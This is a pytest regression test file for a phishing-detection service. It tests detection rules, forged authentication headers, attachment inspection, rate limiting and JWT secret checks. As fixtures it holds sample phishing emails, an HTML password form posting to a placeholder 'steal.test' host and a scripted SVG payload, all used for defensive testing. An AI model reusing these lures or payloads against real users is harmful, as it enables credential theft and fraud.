"""Regression tests for Audit Batch 1 findings (#1, #2, #3, #4, #5, #6, #13)."""

from __future__ import annotations

import json
from email.message import EmailMessage
from email.mime.application import MIMEApplication
from email.mime.message import MIMEMessage
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from app.core.config import settings, validate_runtime_security
from app.core.limiter import limiter
from app.db.base import Base
from app.db.session import get_db
from app.eval import run as eval_run
from app.main import app
from app.services.analysis.orchestrator import run as run_analysis
from app.services.email_parser.parser import parse_email


def _make_test_db():
    engine = create_engine(
        "sqlite://",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    Base.metadata.create_all(engine)
    return engine, sessionmaker(bind=engine, autocommit=False, autoflush=False)


def test_finding_1_common_phishing_detected_without_benign_fp():
    """#1: CEO wire-transfer from free-mail and password-expires + external link score >= 25."""
    ceo = EmailMessage()
    ceo["From"] = "CEO Office <ceo.executive.urgent@gmail.com>"
    ceo["To"] = "finance@company.test"
    ceo["Subject"] = "Quick favor needed"
    ceo.set_content("Are you at your desk? Please send a wire transfer payment of $18,500 today.")
    ceo_out = run_analysis(parse_email(ceo.as_bytes()), _include_brain=False)
    assert ceo_out["score"].score >= 25.0
    assert ceo_out["score"].verdict != "BENIGN"
    assert "CNT-FREEMAIL-PAYMENT" in {f.rule_id for f in ceo_out["findings"]}

    pw = EmailMessage()
    pw["From"] = "IT Support <support@acme-corp.test>"
    pw["To"] = "employee@acme-corp.test"
    pw["Subject"] = "Your password expires today"
    pw.set_content("Please verify your account now at https://login-check.evil.test/session")
    pw_out = run_analysis(parse_email(pw.as_bytes()), _include_brain=False)
    assert pw_out["score"].score >= 25.0
    assert pw_out["score"].verdict != "BENIGN"
    assert "CNT-CREDENTIAL-LINK" in {f.rule_id for f in pw_out["findings"]}

    # Benign same-domain reset email should NOT fire CNT-CREDENTIAL-LINK.
    benign_pw = EmailMessage()
    benign_pw["From"] = "noreply@acme-corp.test"
    benign_pw["To"] = "employee@acme-corp.test"
    benign_pw["Subject"] = "Password reset requested"
    benign_pw.set_content("Reset your password at https://portal.acme-corp.test/reset?token=abc")
    benign_out = run_analysis(parse_email(benign_pw.as_bytes()), _include_brain=False)
    assert "CNT-CREDENTIAL-LINK" not in {f.rule_id for f in benign_out["findings"]}


def test_finding_2_forged_authentication_results_marked_unverified(monkeypatch):
    """#2: Untrusted Authentication-Results headers are shown as unverified and never bypass checks."""
    msg = EmailMessage()
    msg["From"] = '"Microsoft Support" <spoof@attacker.test>'
    msg["To"] = "user@corp.test"
    msg["Subject"] = "Urgent wire transfer invoice"
    msg["List-Unsubscribe"] = "<mailto:unsub@attacker.test>"
    msg["Authentication-Results"] = "mx.google.com; spf=pass dkim=pass dmarc=pass"
    msg.set_content("Urgent wire transfer required immediately.")

    # Fail-closed default: empty TRUSTED_AUTHSERV_IDS trusts no header.
    monkeypatch.setattr(settings, "TRUSTED_AUTHSERV_IDS", "")
    parsed = parse_email(msg.as_bytes())
    assert parsed.auth_results
    assert all(not r.trusted for r in parsed.auth_results)
    out = run_analysis(parsed, _include_brain=False)
    auth_ev = [e for e in out["evidence"] if e.type == "AUTHENTICATION" and e.source == "Authentication-Results"]
    assert auth_ev
    assert all(e.value.endswith("=unverified") for e in auth_ev)
    assert out["results"][0].data["observed"]["SPF"]["result"] == "UNVERIFIED"
    assert out["results"][0].data["observed"]["DKIM"]["result"] == "UNVERIFIED"
    assert out["results"][0].data["observed"]["DMARC"]["result"] == "UNVERIFIED"
    assert out["results"][0].data["esp_aligned"] is False
    assert "AUTH-DISP-BRAND" in {f.rule_id for f in out["findings"]}
    assert "CNT-URGENCY" in {f.rule_id for f in out["findings"]}

    # When our own MTA is configured, only its header is trusted; a forged second header remains unverified.
    monkeypatch.setattr(settings, "TRUSTED_AUTHSERV_IDS", "mx.corp.test")
    multi_hdr = EmailMessage()
    multi_hdr["From"] = "sender@example.test"
    multi_hdr["To"] = "user@corp.test"
    multi_hdr["Subject"] = "Dual auth headers"
    multi_hdr.add_header("Authentication-Results", "evil.attacker; spf=pass dkim=pass dmarc=pass")
    multi_hdr.add_header("Authentication-Results", "mx.corp.test; spf=fail dkim=fail dmarc=fail")
    multi_hdr.set_content("Hello")
    parsed2 = parse_email(multi_hdr.as_bytes())
    assert any(r.trusted and r.result == "fail" for r in parsed2.auth_results)
    assert any(not r.trusted and r.authserv_id == "evil.attacker" for r in parsed2.auth_results)
    out2 = run_analysis(parsed2, _include_brain=False)
    assert out2["results"][0].data["observed"]["SPF"]["result"] == "FAIL"
    assert out2["score"].breakdown["AUTHENTICATION"] == 25


def test_finding_3_html_and_svg_attachments_inspected_statically():
    """#3: Attached HTML password forms and scripted SVGs score >= 25 without execution."""
    msg = MIMEMultipart("mixed")
    msg["From"] = "docs@files.test"
    msg["To"] = "victim@corp.test"
    msg["Subject"] = "Shared document"
    msg.attach(MIMEText("Please open the attached form to view your document.", "plain"))
    html_form = b'<html><body><form action="https://steal.test/post"><input type="password" name="pw"></form></body></html>'
    att = MIMEApplication(html_form, _subtype="html")
    att.add_header("Content-Disposition", "attachment", filename="login.html")
    msg.attach(att)

    out = run_analysis(parse_email(msg.as_bytes()), _include_brain=False)
    rule_ids = {f.rule_id for f in out["findings"]}
    assert "ATT-ACTIVE-MARKUP" in rule_ids
    assert "ATT-CREDENTIAL-FORM" in rule_ids
    assert out["score"].score >= 25.0
    assert out["score"].verdict != "BENIGN"

    svg_msg = MIMEMultipart("mixed")
    svg_msg["From"] = "design@files.test"
    svg_msg["To"] = "victim@corp.test"
    svg_msg["Subject"] = "Updated graphic"
    svg_msg.attach(MIMEText("See attached SVG.", "plain"))
    svg_part = MIMEApplication(b'<svg onload="fetch(1)"><script>alert(1)</script></svg>', _subtype="svg+xml")
    svg_part.add_header("Content-Disposition", "inline", filename="preview.svg")
    svg_msg.attach(svg_part)

    svg_out = run_analysis(parse_email(svg_msg.as_bytes()), _include_brain=False)
    assert "ATT-CREDENTIAL-FORM" in {f.rule_id for f in svg_out["findings"]}
    assert svg_out["score"].score >= 25.0


def test_finding_4_attached_rfc822_email_retains_worst_verdict(monkeypatch):
    """#4: A malicious email attached via message/rfc822 keeps its verdict and score."""
    monkeypatch.setattr(settings, "TRUSTED_AUTHSERV_IDS", "mx.corp.test")

    inner = EmailMessage()
    inner["From"] = '"PayPal Security (paypal.com)" <notice@paypa1-example.test>'
    inner["Reply-To"] = "steal@drop.test"
    inner["To"] = "victim@corp.test"
    inner["Subject"] = "Urgent account verification"
    inner["Authentication-Results"] = "mx.corp.test; spf=fail dkim=fail dmarc=fail"
    inner.set_content("Verify your password immediately at https://paypa1-example.test/login")

    standalone_out = run_analysis(parse_email(inner.as_bytes()), _include_brain=False)
    assert standalone_out["score"].verdict in {"PHISHING", "MALICIOUS"}

    outer = MIMEMultipart("mixed")
    outer["From"] = "colleague@corp.test"
    outer["To"] = "soc@corp.test"
    outer["Subject"] = "FYI forwarding this message"
    outer.attach(MIMEText("Could you take a look at the attached email?", "plain"))
    outer.attach(MIMEMessage(inner))

    outer_out = run_analysis(parse_email(outer.as_bytes()), _include_brain=False)
    assert outer_out["score"].verdict == standalone_out["score"].verdict
    assert outer_out["score"].score >= standalone_out["score"].score
    assert any(f.title.startswith("[Attached email]") for f in outer_out["findings"])
    assert any("Attached email" in w for w in outer_out["warnings"])


def test_finding_5_rate_limits_block_random_api_keys_and_login_spraying(monkeypatch):
    """#5: SlowAPIMiddleware enforces default limit on bad keys and login stays per-IP."""
    engine, Session = _make_test_db()
    app.dependency_overrides[get_db] = lambda: Session()
    monkeypatch.setattr("app.main.engine", engine)
    monkeypatch.setattr(settings, "DEMO_MODE", False)
    monkeypatch.setattr(settings, "AUTH_ENFORCE", True)
    monkeypatch.setattr(settings, "ADMIN_API_KEY", "strong-admin-key-2026-xyz")
    monkeypatch.setattr(settings, "REDIS_URL", "")

    orig_enabled = limiter.enabled
    limiter.enabled = True
    limiter.reset()
    try:
        with TestClient(app) as client:
            # Login endpoint strictly per-IP even with distinct random API keys on each attempt.
            login_statuses = [
                client.post(
                    "/api/v1/auth/login",
                    json={"email": "nobody@corp.test", "password": "wrong", "tenant_slug": "default"},
                    headers={"X-API-Key": f"random-fake-key-{i}"},
                ).status_code
                for i in range(17)
            ]
            assert 429 in login_statuses

            limiter.reset()
            # Default limit enforced across routes without explicit @limiter.limit decorators.
            bad_key_statuses = [
                client.get(
                    "/api/v1/investigations",
                    headers={"X-API-Key": f"spray-random-key-{i}"},
                ).status_code
                for i in range(125)
            ]
            assert 429 in bad_key_statuses

            # Liveness probe stays exempt from rate limiting.
            assert client.get("/health").status_code == 200
    finally:
        limiter.enabled = orig_enabled
        limiter.reset()
        app.dependency_overrides.clear()
        engine.dispose()


def test_finding_6_default_jwt_secret_rejected_and_compose_requires_env(monkeypatch):
    """#6: Base docker-compose.yml requires JWT_SECRET and config rejects the old published default."""
    compose_text = (Path(__file__).resolve().parents[4] / "docker-compose.yml").read_text(encoding="utf-8")
    assert "dev-local-jwt-secret-change-in-production-32bytes" not in compose_text
    assert "${JWT_SECRET:?JWT_SECRET must be set}" in compose_text

    monkeypatch.setattr(settings, "DEMO_MODE", False)
    monkeypatch.setattr(settings, "AUTH_ENFORCE", True)
    monkeypatch.setattr(settings, "JWT_SECRET", "dev-local-jwt-secret-change-in-production-32bytes")
    with pytest.raises(RuntimeError, match="JWT_SECRET"):
        validate_runtime_security()


def test_finding_13_nightly_eval_out_flag_and_schema(tmp_path: Path):
    """#13: eval.run supports --out and workflow reads detection.layers.deterministic_only."""
    out_file = tmp_path / "nested" / "eval-nightly.json"
    rc = eval_run.main(["--split", "test", "--variants", "3", "--out", str(out_file)])
    assert rc == 0
    assert out_file.is_file()
    report = json.loads(out_file.read_text(encoding="utf-8"))
    det = report["detection"]["layers"]["deterministic_only"]
    assert 0.0 <= det["f1"] <= 1.0

    wf_path = Path(__file__).resolve().parents[4] / ".github" / "workflows" / "nightly-eval.yml"
    wf_text = wf_path.read_text(encoding="utf-8")
    assert 'report["detection"]["layers"]["deterministic_only"]' in wf_text
